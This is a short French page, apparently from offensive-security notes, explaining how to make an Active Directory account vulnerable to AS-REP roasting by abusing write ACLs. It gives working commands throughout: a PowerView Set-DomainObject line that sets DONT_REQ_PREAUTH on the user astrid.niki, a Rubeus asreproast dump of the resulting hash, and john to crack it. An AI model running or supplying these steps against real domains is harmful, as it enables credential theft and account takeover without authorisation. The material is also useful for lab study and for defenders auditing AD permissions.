---
icon: ticket
---

# Activer la vulnérabilité AS-REP via une ACL

### Principe

Dans certains cas, un utilisateur n’a pas l’option `Do not require Kerberos preauthentication`.

Mais si on possède des droits d’écriture sur cet utilisateur, par exemple :

```bash
GenericAll
GenericWrite
WriteAllProperties
```

on peut modifier son attribut `userAccountControl`.

<figure><img src="../../.gitbook/assets/{FAC8EB71-B662-4726-80F7-FD8BCC583B8E}.png" alt=""><figcaption></figcaption></figure>

### Exemple avec `astrid.niki`

L'utilisateur `user1` possède un droit d’écriture sur :

```bash
astrid.niki
```

On active alors l’option `DONT_REQ_PREAUTH` avec PowerView :

{% code overflow="wrap" %}
```powershell
Set-DomainObject -Identity astrid.niki -XOR @{useraccountcontrol=4194304}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{771DF3D4-D4B7-4E41-91EA-1D62ABE0982B}.png" alt=""><figcaption></figcaption></figure>

### Relancer AS-REP Roasting

Après modification, l’utilisateur apparaît dans les résultats :

{% code overflow="wrap" %}
```powershell
.\Rubeus.exe asreproast /format:john /outfile:hash.john
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{712BE102-1190-4BE4-99C1-41C50FD86EBD}.png" alt=""><figcaption></figcaption></figure>

Puis on cracke le hash :

{% code overflow="wrap" %}
```bash
john hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{35435421-ED88-441E-8AAA-A349A919BD98}.png" alt=""><figcaption></figcaption></figure>
